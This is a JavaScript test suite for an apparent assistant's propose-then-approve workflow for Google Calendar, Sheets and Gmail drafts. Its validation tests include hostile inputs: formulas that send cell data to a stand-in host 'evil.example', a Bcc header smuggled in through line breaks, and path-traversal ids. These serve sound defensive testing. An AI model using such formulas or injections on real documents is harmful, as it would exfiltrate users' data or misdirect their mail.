// End-to-end behaviour of Phase 2 against in-memory fakes of Google: propose (writes nothing), review,
// approve (writes exactly once), and every way an approval can be refused.
import { test, beforeEach } from "node:test";
import assert from "node:assert/strict";
import { googleError, makeFakeGmail, msg } from "./support/fake-gmail.mjs";
import { EVENT, makeFakeCalendar } from "./support/fake-calendar.mjs";
import { SHEET_ID, makeFakeSheets } from "./support/fake-sheets.mjs";
import { createProposalToken } from "../src/lib/proposals.ts";
import { createMemoryStore, setStoreForTests } from "../src/lib/store.ts";
import { approveProposal, describeProposal } from "../src/lib/edits/approve.ts";
import { ProposalError } from "../src/lib/edits/errors.ts";
import { proposeCalendarDelete, proposeCalendarUpdate, getEventDetails } from "../src/lib/edits/calendar-edits.ts";
import {
  getSpreadsheetInfo,
  proposeSheetAppend,
  proposeSheetClear,
  proposeSheetUpdate,
  readSheetRange,
  resolveSpreadsheetId,
} from "../src/lib/edits/sheet-edits.ts";
import { proposeEmailDraft } from "../src/lib/edits/gmail-drafts.ts";
import { DRAFTS_CONNECT_HREF } from "../src/lib/problems.ts";
import { SCOPE_GROUPS, groupStatus } from "../src/lib/scopes.ts";

const SECRET = "s".repeat(40);
const NOW = Date.parse("2026-12-14T09:00:00+05:30");
process.env.SESSION_SECRET = SECRET;
process.env.GOOGLE_SHEET_ID = SHEET_ID;
process.env.GOOGLE_REDIRECT_URI = "http://localhost:3000/api/auth/google/callback";

beforeEach(() => {
  setStoreForTests(createMemoryStore());
  for (const k of ["__fakeCalendar", "__fakeSheets", "__fakeGmail", "__connectionStatus"]) delete globalThis[k];
});

const link = (proposed) => createProposalToken(proposed.proposal, SECRET, NOW);
const approve = (token, at = NOW + 1000) => approveProposal(token, { secret: SECRET, now: at });
const review = (token, at = NOW + 1000) => describeProposal(token, { secret: SECRET, now: at });
const installCalendar = (events) => (globalThis.__fakeCalendar = makeFakeCalendar(events));
const TASKS = () => [
  ["id", "title", "status"],
  ["t1", "Send quote", "todo"],
  ["t2", "Call Asha", "todo"],
];
const installSheets = (tabs = { Tasks: TASKS() }) => (globalThis.__fakeSheets = makeFakeSheets({ tabs }));

// ======================================================================
// calendar
// ======================================================================

test("proposing a calendar change writes nothing, and says exactly what would change", async () => {
  const cal = installCalendar();
  const p = await proposeCalendarUpdate({ event_id: "evt1", title: "Team sync", start_iso: "2026-12-14T15:00:00" });
  assert.equal(cal.writes.length, 0, "a proposal must never write");
  assert.deepEqual(p.proposal.changes, {
    title: "Team sync",
    start: "2026-12-14T15:00:00+05:30",
    end: "2026-12-14T15:30:00+05:30", // moving only the start keeps the 30-minute length
  });
  assert.match(p.preview.summary, /title and the time of "Team standup"/);
  const when = p.preview.fields.find((f) => f.label === "When");
  assert.match(when.before, /10:00 – 10:30 AM/);
  assert.match(when.after, /3:00 – 3:30 PM/);
  assert.ok(p.preview.warnings.some((w) => /1 guest on this event won't be emailed/.test(w)));
  assert.equal(p.preview.destructive, false);
});

test("approving applies the change once, without emailing guests, guarded by the event's version", async () => {
  const cal = installCalendar();
  const token = link(await proposeCalendarUpdate({ event_id: "evt1", title: "Team sync", start_iso: "2026-12-14T15:00:00" }));
  const result = await approve(token);
  assert.equal(result.ok, true);
  assert.equal(result.outcome.title, "Event updated");
  assert.match(result.outcome.link.href, /calendar\.google\.com/);
  assert.equal(cal.writes.length, 1);
  const [call] = cal.writes;
  assert.equal(call.name, "events.patch");
  assert.equal(call.args.sendUpdates, "none");
  assert.equal(call.options.headers["If-Match"], '"v1"', "the event's version is sent so a late edit by someone else wins");
  assert.equal(call.args.requestBody.summary, "Team sync");
  assert.deepEqual(call.args.requestBody.start, { dateTime: "2026-12-14T15:00:00+05:30", timeZone: "Asia/Kolkata" });
  assert.equal(cal.store.get("evt1").summary, "Team sync");
});

test("guests are emailed only when asked for", async () => {
  const cal = installCalendar();
  await approve(link(await proposeCalendarUpdate({ event_id: "evt1", location: "Zoom", notify_guests: true })));
  assert.equal(cal.writes[0].args.sendUpdates, "all");
});

test("changes that are already true, or can't be understood, are refused before any link is made", async () => {
  installCalendar([EVENT(), EVENT({ id: "allday", start: { date: "2026-12-14" }, end: { date: "2026-12-15" } }), EVENT({ id: "gone", status: "cancelled" })]);
  const refuse = (input, pattern) => assert.rejects(proposeCalendarUpdate(input), (e) => e instanceof ProposalError && pattern.test(e.message), JSON.stringify(input));
  await refuse({ event_id: "evt1", title: "Team standup" }, /Nothing would change/);
  await refuse({ event_id: "evt1" }, /Say what to change/);
  await refuse({ event_id: "evt1", title: "   " }, /can't be empty/);
  await refuse({ event_id: "evt1", start_iso: "next tuesday" }, /start_iso isn't a date and time/);
  await refuse({ event_id: "evt1", end_iso: "2026-12-14T09:00:00" }, /end has to be after the start/);
  await refuse({ event_id: "evt1", end_iso: "2027-03-01T10:00:00" }, /longer than 31 days/);
  await refuse({ event_id: "allday", start_iso: "2026-12-15T10:00:00" }, /all-day event/);
  await refuse({ event_id: "gone", title: "x" }, /already deleted/);
  await refuse({ event_id: "nope", title: "x" }, /no calendar event with that id/);
  await refuse({ event_id: "../../etc", title: "x" }, /isn't a calendar event id/);
});

test("an event changed after it was proposed is refused, not overwritten", async () => {
  const cal = installCalendar();
  const token = link(await proposeCalendarUpdate({ event_id: "evt1", title: "Team sync" }));
  cal.touch("evt1", { summary: "Someone else's edit" });

  const shown = await review(token);
  assert.equal(shown.ok, true);
  assert.match(shown.stale, /changed after the change was proposed/, "the review page says so and hides the approve button");

  const result = await approve(token);
  assert.equal(result.ok, false);
  assert.match(result.problem.title, /changed in the meantime/);
  assert.equal(result.retry, false);
  assert.equal(cal.writes.length, 0);
  assert.equal(cal.store.get("evt1").summary, "Someone else's edit");
});

test("an edit that sneaks in between reading and writing is caught by Google's version check", async () => {
  const cal = installCalendar();
  const token = link(await proposeCalendarUpdate({ event_id: "evt1", title: "Team sync" }));
  const realGet = cal.events.get;
  cal.events.get = async (a) => {
    const r = await realGet(a);
    cal.touch("evt1", { description: "edited in the last instant" });
    return r;
  };
  const result = await approve(token);
  assert.equal(result.ok, false);
  assert.match(result.problem.title, /changed in the meantime/);
  assert.equal(cal.store.get("evt1").summary, "Team standup", "our change was not applied");
});

test("deleting needs its own approval, is marked destructive, and removes only that event", async () => {
  const cal = installCalendar([EVENT(), EVENT({ id: "evt2", summary: "Other" })]);
  const p = await proposeCalendarDelete({ event_id: "evt1" });
  assert.equal(cal.writes.length, 0);
  assert.equal(p.preview.destructive, true);
  assert.equal(p.preview.confirmLabel, "Delete event");
  const result = await approve(link(p));
  assert.equal(result.ok, true);
  assert.equal(cal.writes.length, 1);
  assert.equal(cal.writes[0].name, "events.delete");
  assert.equal(cal.writes[0].args.sendUpdates, "none");
  assert.equal(cal.store.has("evt1"), false);
  assert.equal(cal.store.has("evt2"), true);
});

test("repeating events say which part changes", async () => {
  installCalendar([
    EVENT({ id: "series", recurrence: ["RRULE:FREQ=WEEKLY"] }),
    EVENT({ id: "series_20261214T043000Z", recurringEventId: "series" }),
  ]);
  const whole = await proposeCalendarDelete({ event_id: "series" });
  assert.ok(whole.preview.warnings.some((w) => /removes every occurrence/.test(w)));
  const one = await proposeCalendarDelete({ event_id: "series_20261214T043000Z" });
  assert.ok(one.preview.warnings.some((w) => /Only this one occurrence is deleted/.test(w)));
});

test("get_calendar_event reads everything the assistant needs, guests included", async () => {
  installCalendar();
  const e = await getEventDetails("evt1");
  assert.equal(e.title, "Team standup");
  assert.equal(e.guest_count, 2);
  assert.equal(e.guests.find((g) => g.is_me).email, "me@example.com");
  assert.match(e.when, /Mon 14 Dec · 10:00 – 10:30 AM/);
  assert.equal(e.repeats, false);
});

test("an event that disappears before approval is explained to the owner in plain words", async () => {
  const cal = installCalendar();
  const token = link(await proposeCalendarUpdate({ event_id: "evt1", title: "Team sync" }));
  cal.store.delete("evt1");

  const shown = await review(token);
  assert.equal(shown.ok, false);
  assert.match(shown.problem.body, /no longer exists/);
  assert.doesNotMatch(shown.problem.body, /get_today_schedule|get_upcoming_events/, "the owner shouldn't see the assistant's tool names");

  const result = await approve(token);
  assert.equal(result.ok, false);
  assert.match(result.problem.body, /no longer exists/);
  assert.equal(cal.writes.length, 0);
});

// ======================================================================
// one use per link, and every way a link can fail
// ======================================================================

test("a link can be used once: a second approval is refused and nothing is written twice", async () => {
  const cal = installCalendar();
  const token = link(await proposeCalendarUpdate({ event_id: "evt1", title: "Team sync" }));
  assert.equal((await approve(token)).ok, true);
  const again = await approve(token);
  assert.equal(again.ok, false);
  assert.match(again.problem.title, /already handled/);
  assert.equal(cal.writes.length, 1);
  const shown = await review(token);
  assert.equal(shown.ok, false, "refreshing the review page after approving shows 'already handled', not another button");
});

test("expired, forged and wrong-secret links are all refused without touching Google", async () => {
  const cal = installCalendar();
  const token = link(await proposeCalendarUpdate({ event_id: "evt1", title: "Team sync" }));
  const before = cal.calls.length;
  for (const bad of [await approve(token, NOW + 31 * 60_000), await approve("nonsense"), await approve(null), await approveProposal(token, { secret: "x".repeat(40), now: NOW }), await approveProposal(token, { secret: null, now: NOW })]) {
    assert.equal(bad.ok, false);
    assert.match(bad.problem.title, /isn't valid any more/);
  }
  assert.equal(cal.calls.length, before, "no Google call for a bad link");
});

test("when Google turns the request down, nothing was written and the same link can be tried again", async () => {
  const cal = installCalendar();
  const token = link(await proposeCalendarUpdate({ event_id: "evt1", title: "Team sync" }));
  const realGet = cal.events.get;
  cal.events.get = async () => {
    throw googleError(400, { error: "invalid_grant" }, "invalid_grant"); // the saved Google connection ran out
  };
  const first = await approve(token);
  assert.equal(first.ok, false);
  assert.equal(first.problem.kind, "expired");
  assert.equal(first.retry, true);

  cal.events.get = realGet; // the owner reconnects Google and presses the button again
  assert.equal((await approve(token)).ok, true);
});

test("when Google doesn't confirm either way, the link is NOT reusable and the owner is told to check first", async () => {
  const cal = installCalendar();
  const token = link(await proposeCalendarUpdate({ event_id: "evt1", title: "Team sync" }));
  cal.events.patch = async () => {
    throw googleError(503, {}, "Backend Error");
  };
  const result = await approve(token);
  assert.equal(result.ok, false);
  assert.match(result.problem.body, /may or may not have gone through/);
  assert.equal(result.retry, false);
  assert.equal((await approve(token)).problem.title, "This change was already handled");
});

test("two approvals at the same moment: exactly one goes through", async () => {
  const cal = installCalendar();
  const token = link(await proposeCalendarUpdate({ event_id: "evt1", title: "Team sync" }));
  const [a, b] = await Promise.all([approve(token), approve(token)]);
  assert.deepEqual([a.ok, b.ok].sort(), [false, true]);
  assert.equal(cal.writes.length, 1);
});

test("if the shared store can't be reached, the link is refused and nothing is written", async () => {
  const cal = installCalendar();
  const token = link(await proposeCalendarUpdate({ event_id: "evt1", title: "Team sync" }));
  const down = async () => {
    throw new Error("storage is down");
  };
  setStoreForTests({ kind: "upstash", get: down, set: down, setIfAbsent: down, del: down });
  const shown = await review(token);
  assert.equal(shown.ok, false);
  assert.match(shown.problem.title, /Couldn't check this link/);
  const result = await approve(token);
  assert.equal(result.ok, false);
  assert.equal(result.retry, true, "nothing happened, so it is fine to try again");
  assert.match(result.problem.body, /Nothing was changed/);
  assert.equal(cal.writes.length, 0);

  setStoreForTests(createMemoryStore()); // storage is back
  assert.equal((await approve(token)).ok, true);
  assert.equal(cal.writes.length, 1);
});

// ======================================================================
// spreadsheets
// ======================================================================

test("spreadsheet ids: accepts an id or a link, falls back to the tracker, refuses nonsense", async () => {
  assert.equal(await resolveSpreadsheetId(SHEET_ID), SHEET_ID);
  assert.equal(await resolveSpreadsheetId(`https://docs.google.com/spreadsheets/d/${SHEET_ID}/edit#gid=0`), SHEET_ID);
  assert.equal(await resolveSpreadsheetId(""), SHEET_ID);
  await assert.rejects(() => resolveSpreadsheetId("short"), ProposalError);
  await assert.rejects(() => resolveSpreadsheetId("../../etc/passwd"), ProposalError);
  const saved = process.env.GOOGLE_SHEET_ID;
  delete process.env.GOOGLE_SHEET_ID;
  try {
    await assert.rejects(() => resolveSpreadsheetId(undefined), /tracker sheet isn't set up/);
  } finally {
    process.env.GOOGLE_SHEET_ID = saved;
  }
});

test("reading: tabs, cells, and a size cap that keeps whole rows", async () => {
  installSheets({ Tasks: TASKS(), Big: Array.from({ length: 700 }, (_, i) => [`r${i}`, "a", "b", "c"]) });
  const info = await getSpreadsheetInfo();
  assert.equal(info.title, "Daily Tracker");
  assert.deepEqual(info.tabs.map((t) => t.name), ["Tasks", "Big"]);
  const r = await readSheetRange({ range: "Tasks!A1:C2" });
  assert.deepEqual(r.values, [["id", "title", "status"], ["t1", "Send quote", "todo"]]);
  assert.equal((await readSheetRange({ range: "Tasks!B:B" })).values.length, 3, "whole columns are fine for reading");
  const big = await readSheetRange({ range: "Big!A1:D700" });
  assert.equal(big.truncated, true);
  assert.equal(big.values.length, 500);
  await assert.rejects(readSheetRange({ range: "A1:C2" }), /no tab name/);
  await assert.rejects(readSheetRange({ range: "Nope!A1:C2" }), ProposalError);
});

test("proposing a cell change writes nothing and shows a before/after grid", async () => {
  const sheets = installSheets();
  const p = await proposeSheetUpdate({ range: "Tasks!C2:C3", values: [["done"], ["doing"]] });
  assert.equal(sheets.writes.length, 0);
  assert.equal(p.preview.confirmLabel, "Approve change");
  assert.match(p.preview.summary, /Change 2 cells in Tasks!C2:C3 of "Daily Tracker"/);
  assert.equal(p.preview.grid.columns[0], "C");
  assert.deepEqual(p.preview.grid.rows.map((r) => r.label), ["2", "3"]);
  assert.deepEqual(p.preview.grid.rows[0].cells[0], { text: "done", was: "todo", status: "changed" });
});

test("approving a cell change writes exactly those cells, as plain values", async () => {
  const sheets = installSheets();
  const result = await approve(link(await proposeSheetUpdate({ range: "Tasks!C2:C3", values: [["done"], ["doing"]] })));
  assert.equal(result.ok, true);
  assert.equal(result.outcome.title, "Cells updated");
  assert.match(result.outcome.link.href, /gid=100/);
  assert.equal(sheets.writes.length, 1);
  assert.equal(sheets.writes[0].args.valueInputOption, "RAW");
  assert.equal(sheets.writes[0].args.range, "'Tasks'!C2:C3");
  assert.deepEqual(sheets.tab("Tasks").map((r) => r[2]), ["status", "done", "doing"]);
});

test("a single cell means 'start here' and the block is sized to the values; mismatched blocks are refused", async () => {
  installSheets();
  const p = await proposeSheetUpdate({ range: "Tasks!B2", values: [["Send quote v2", "done"], ["Call Asha v2", "done"]] });
  assert.equal(p.proposal.range, "Tasks!B2:C3");
  await assert.rejects(proposeSheetUpdate({ range: "Tasks!B2:C4", values: [["a", "b"], ["c", "d"]] }), /covers 3 rows × 2 columns, but you sent 2 rows × 2 columns/);
});

test("numbers stay numbers, and a write that changes nothing is refused", async () => {
  const sheets = installSheets({ Tasks: [["qty"], [1]] });
  await approve(link(await proposeSheetUpdate({ range: "Tasks!A2", values: [[5]] })));
  assert.equal(sheets.writes[0].args.requestBody.values[0][0], 5);
  await assert.rejects(proposeSheetUpdate({ range: "Tasks!A2", values: [[5]] }), /Nothing would change/);
});

test("ranges must name a real tab, an exact block, and stay under 500 cells", async () => {
  installSheets();
  await assert.rejects(proposeSheetUpdate({ range: "C2:C3", values: [["x"], ["y"]] }), /no tab name/);
  await assert.rejects(proposeSheetUpdate({ range: "Tasks!C:C", values: [["x"]] }), /Whole columns/);
  await assert.rejects(proposeSheetUpdate({ range: "Nope!A1", values: [["x"]] }), /no tab called "Nope".*Its tabs are: "Tasks"/);
  await assert.rejects(proposeSheetUpdate({ range: "Tasks!A1", values: Array.from({ length: 501 }, () => ["x"]) }), /limit is 500/);
  await assert.rejects(proposeSheetUpdate({ spreadsheet_id: "x".repeat(44), range: "Tasks!A1", values: [["x"]] }), /No spreadsheet with that id/);
});

test("formulas: plain text by default, calculated only when asked, and anything that fetches from the web is refused", async () => {
  const sheets = installSheets();
  const plain = await proposeSheetUpdate({ range: "Tasks!D1", values: [["=SUM(A1:A2)"]] });
  assert.ok(plain.preview.warnings.some((w) => /start with "=" and will be saved as plain text/.test(w)));
  await approve(link(plain));
  assert.equal(sheets.writes[0].args.valueInputOption, "RAW");

  const live = await proposeSheetUpdate({ range: "Tasks!E1", values: [["=SUM(A1:A2)"]], interpret_formulas: true });
  assert.ok(live.preview.warnings.some((w) => /calculated as formulas/.test(w)));
  await approve(link(live));
  assert.equal(sheets.writes[1].args.valueInputOption, "USER_ENTERED");

  for (const f of ['=IMPORTDATA("http://evil.example/?d="&A1)', '=IMAGE("http://evil.example/?d="&A1)', "=importxml(A1,\"//x\")"]) {
    await assert.rejects(proposeSheetUpdate({ range: "Tasks!F1", values: [[f]], interpret_formulas: true }), /fetches from the web/, f);
  }
  const risky = await proposeSheetUpdate({ range: "Tasks!G1", values: [['=HYPERLINK("http://x.example","x")']], interpret_formulas: true });
  assert.ok(risky.preview.warnings.some((w) => /IMPORTRANGE \/ HYPERLINK/.test(w)));
});

test("cells edited after a change was proposed are never overwritten", async () => {
  const sheets = installSheets();
  const token = link(await proposeSheetUpdate({ range: "Tasks!C2", values: [["done"]] }));
  sheets.touch("Tasks", 2, 3, "doing"); // someone else edits the same cell
  assert.match((await review(token)).stale, /Those cells were changed/);
  const result = await approve(token);
  assert.equal(result.ok, false);
  assert.equal(sheets.writes.length, 0);
  assert.equal(sheets.tab("Tasks")[1][2], "doing");
  // ...but an edit elsewhere on the tab doesn't matter
  const token2 = link(await proposeSheetUpdate({ range: "Tasks!C3", values: [["done"]] }));
  sheets.touch("Tasks", 2, 1, "t1-edited");
  assert.equal((await approve(token2)).ok, true);
});

test("adding rows shows them under the header and appends at the bottom", async () => {
  const sheets = installSheets();
  const p = await proposeSheetAppend({ tab: "tasks", values: [["t3", "Book studio", "todo"]] });
  assert.equal(sheets.writes.length, 0);
  assert.equal(p.proposal.tab, "Tasks", "the tab's real name is used, not the spelling that was passed");
  assert.deepEqual(p.preview.grid.columns, ["id", "title", "status"]);
  assert.equal(p.preview.grid.rows[0].label, "New");
  const result = await approve(link(p));
  assert.equal(result.ok, true);
  assert.equal(sheets.writes[0].args.insertDataOption, "INSERT_ROWS");
  assert.equal(sheets.writes[0].args.range, "'Tasks'!A:A");
  assert.deepEqual(sheets.tab("Tasks")[3], ["t3", "Book studio", "todo"]);
  await assert.rejects(proposeSheetAppend({ tab: "Nope", values: [["x"]] }), /no tab called "Nope"/);
});

test("clearing shows what would be erased, needs the red button, and refuses an already-empty block", async () => {
  const sheets = installSheets();
  const p = await proposeSheetClear({ range: "Tasks!A2:C3" });
  assert.equal(sheets.writes.length, 0);
  assert.equal(p.preview.destructive, true);
  assert.equal(p.preview.confirmLabel, "Clear cells");
  assert.match(p.preview.summary, /Erase 6 filled cells in Tasks!A2:C3/);
  assert.equal(p.preview.grid.rows[0].cells[1].status, "removed");
  assert.equal((await approve(link(p))).ok, true);
  assert.equal(sheets.writes[0].name, "values.clear");
  assert.equal(sheets.tab("Tasks")[0][0], "id", "the header row is untouched");
  assert.ok(sheets.tab("Tasks").slice(1).every((r) => r.every((c) => c === "")));
  await assert.rejects(proposeSheetClear({ range: "Tasks!A2:C3" }), /already empty/);
  await assert.rejects(proposeSheetClear({ range: "Tasks!A1:A20000" }), /Clear at most 10000/);
});

// ======================================================================
// email drafts
// ======================================================================

const decodeRaw = (raw) => Buffer.from(raw, "base64url").toString("utf8");
const header = (mime, name) => new RegExp(`^${name}: (.*)$`, "im").exec(mime)?.[1];
const bodyOf = (mime) => Buffer.from(mime.split("\r\n\r\n")[1].replace(/\r\n/g, ""), "base64").toString("utf8");
const REPLY_FIXTURE = () => ({
  messages: {
    m1: msg({ id: "m1", threadId: "th1", from: "Asha Menon <asha@client.com>", subject: "Quote?", extra: { "Message-ID": "<abc@mail.example>", References: "<old@mail.example>" } }),
    m2: msg({ id: "m2", threadId: "th2", from: "Bob <bob@client.com>", subject: "Re: RE: Timing", extra: { "Message-ID": "<bob1@mail.example>", "Reply-To": "billing@client.com" } }),
  },
});

test("a draft needs the optional drafts permission, and the owner is told how to give it", async () => {
  globalThis.__fakeGmail = makeFakeGmail();
  const coreOnly = SCOPE_GROUPS.filter((g) => !g.optional).flatMap((g) => g.scopes);
  globalThis.__connectionStatus = { state: "connected", groups: groupStatus(coreOnly) };
  await assert.rejects(proposeEmailDraft({ to: ["a@example.com"], subject: "Hi", body: "Hello" }), /aren't allowed yet.*Setup.*Allow.*Gmail drafts/);
  globalThis.__connectionStatus = { state: "expired", message: "The saved Google connection expired or was revoked. Reconnect to get a fresh token." };
  await assert.rejects(proposeEmailDraft({ to: ["a@example.com"], subject: "Hi", body: "Hello" }), /expired or was revoked/);
});

test("proposing a draft saves nothing; approving saves exactly one draft and never sends", async () => {
  const gmail = (globalThis.__fakeGmail = makeFakeGmail());
  const p = await proposeEmailDraft({ to: ["asha@client.com"], cc: ["me@example.com"], subject: "Revised quote", body: "Hi Asha,\nHere is the quote.\n\nThanks" });
  assert.equal(gmail.calls.length, 0, "no Gmail call at all while proposing a plain draft");
  assert.equal(p.preview.confirmLabel, "Save draft");
  assert.deepEqual(p.preview.fields.map((f) => f.label), ["To", "Cc", "Subject"]);
  assert.equal(p.preview.blocks[0].text, "Hi Asha,\nHere is the quote.\n\nThanks");

  const result = await approve(link(p));
  assert.equal(result.ok, true);
  assert.match(result.outcome.message, /Nothing was sent/);
  assert.equal(gmail.callsTo("drafts.create").length, 1);
  const mime = decodeRaw(gmail.callsTo("drafts.create")[0].args.requestBody.message.raw);
  assert.equal(header(mime, "To"), "asha@client.com");
  assert.equal(header(mime, "Cc"), "me@example.com");
  assert.equal(header(mime, "Subject"), "Revised quote");
  assert.equal(bodyOf(mime), "Hi Asha,\r\nHere is the quote.\r\n\r\nThanks");
  assert.equal(gmail.calls.filter((c) => /send/i.test(c.name)).length, 0);
});

test("a reply joins the conversation: thread, In-Reply-To and References, with sensible defaults", async () => {
  const gmail = (globalThis.__fakeGmail = makeFakeGmail(REPLY_FIXTURE()));
  const p = await proposeEmailDraft({ reply_to_message_id: "m1", body: "Sending it today." });
  assert.deepEqual(p.proposal.to, ["asha@client.com"], "defaults to whoever wrote");
  assert.equal(p.proposal.subject, "Re: Quote?");
  assert.equal(p.preview.fields.find((f) => f.label === "In reply to").after, 'Asha Menon: "Quote?"');
  assert.deepEqual(p.preview.warnings, []);
  await approve(link(p));
  const sent = gmail.callsTo("drafts.create")[0].args.requestBody.message;
  assert.equal(sent.threadId, "th1");
  const mime = decodeRaw(sent.raw);
  assert.equal(header(mime, "In-Reply-To"), "<abc@mail.example>");
  assert.equal(header(mime, "References"), "<old@mail.example> <abc@mail.example>");
});

test("reply defaults respect Reply-To, don't stack 'Re:', and warn when addressed to someone else", async () => {
  globalThis.__fakeGmail = makeFakeGmail(REPLY_FIXTURE());
  const p = await proposeEmailDraft({ reply_to_message_id: "m2", body: "ok" });
  assert.deepEqual(p.proposal.to, ["billing@client.com"]);
  assert.equal(p.proposal.subject, "Re: Timing");
  const elsewhere = await proposeEmailDraft({ reply_to_message_id: "m1", to: ["someone.else@example.com"], body: "FYI" });
  assert.ok(elsewhere.preview.warnings.some((w) => /isn't addressed to the person who wrote to you/.test(w)));
});

test("draft input is validated: recipients, subject, body, reply target", async () => {
  globalThis.__fakeGmail = makeFakeGmail(REPLY_FIXTURE());
  const refuse = (input, pattern) => assert.rejects(proposeEmailDraft(input), (e) => e instanceof ProposalError && pattern.test(e.message), JSON.stringify(input).slice(0, 80));
  await refuse({ to: ["a@example.com"], subject: "Hi", body: "   " }, /message is empty/);
  await refuse({ to: [], subject: "Hi", body: "x" }, /Who is it for/);
  await refuse({ subject: "Hi", body: "x" }, /Who is it for/);
  await refuse({ to: ["a@example.com"], body: "x" }, /needs a subject/);
  await refuse({ to: ["Asha <a@example.com>"], subject: "Hi", body: "x" }, /plain email address/);
  await refuse({ to: ["a@example.com"], subject: "Hi\r\nBcc: evil@example.com", body: "x" }, /line breaks/);
  await refuse({ to: Array.from({ length: 11 }, (_, i) => `u${i}@example.com`), subject: "Hi", body: "x" }, /At most 10 recipients/);
  await refuse({ to: ["a@example.com"], subject: "Hi", body: "x".repeat(8001) }, /too long/);
  await refuse({ reply_to_message_id: "nope", body: "x" }, /no email with that id/);
  await refuse({ reply_to_message_id: "../../x", body: "x" }, /isn't an email id/);
});

test("if Google refuses the draft because the permission is missing, the owner gets the button to fix it", async () => {
  globalThis.__fakeGmail = makeFakeGmail({
    fail: (name) => (name === "drafts.create" ? googleError(403, { error: { message: "Request had insufficient authentication scopes.", errors: [{ reason: "insufficientPermissions" }] } }, "Request had insufficient authentication scopes.") : undefined),
  });
  const token = link(await proposeEmailDraft({ to: ["a@example.com"], subject: "Hi", body: "Hello" }));
  const result = await approve(token);
  assert.equal(result.ok, false);
  assert.equal(result.problem.action.href, DRAFTS_CONNECT_HREF);
  assert.equal(result.retry, true, "nothing was saved, so the same link works after allowing drafts");
});
